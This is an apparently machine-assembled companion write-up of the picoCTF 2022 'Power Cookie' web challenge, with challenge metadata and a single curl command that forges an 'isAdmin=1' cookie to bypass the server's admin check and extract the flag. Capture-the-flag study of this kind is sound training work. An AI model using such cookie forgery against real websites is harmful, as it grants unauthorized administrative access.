# Power Cookie

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-97920D2C42F51FB5`
> Repository: Cajac/picoCTF-Writeups
> Original path: picoCTF_2022/Web_Exploitation/Power_Cookie.md
> Source: https://github.com/Cajac/picoCTF-Writeups/blob/294db2d7d9e1280a11735a2e0d68c72338fec598/picoCTF_2022/Web_Exploitation/Power_Cookie.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** picoCTF
**Difficulty:** medium

## Description

Challenge link: https://learn.cylabacademy.org/library/288

## Concept

Challenge link: https://learn.cylabacademy.org/library/288

## Objective

Reproduce the documented solution for Power Cookie and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Challenge information
- Curl Solution

## Tools

curl

## Phases

### analysis: Challenge information

Challenge link: https://learn.cylabacademy.org/library/288

**Expected:** Level: Medium
Points: 200
Tags: picoCTF 2022, Web Exploitation, cookie
Meta Tags: Walkthrough, Walk-through, Write-up, Writeup
Author: LT 'SYREAL' JONES

Description:
Can you get the flag?
Go to this website and see what you can discover.

Hints:
1. Do you know how to modify cookies?

### exploitation: Curl Solution

Now that we have all the information we need to get the flag, we can automate it with curl and grep For additional information, please see the references below.

```bash
┌──(kali㉿kali)-[/mnt/…/picoCTF/picoCTF_2022/Web_Exploitation/Power_Cookie]
└─$ curl -s --cookie "isAdmin=1" http://saturn.picoctf.net:63041/check.php | grep -oE '<REDACTED_FLAG>'
<REDACTED_FLAG>
```

## Source

- Repository: `Cajac/picoCTF-Writeups`
- Path: `picoCTF_2022/Web_Exploitation/Power_Cookie.md`
- Commit: `294db2d7d9e1280a11735a2e0d68c72338fec598`
- URL: https://github.com/Cajac/picoCTF-Writeups/blob/294db2d7d9e1280a11735a2e0d68c72338fec598/picoCTF_2022/Web_Exploitation/Power_Cookie.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
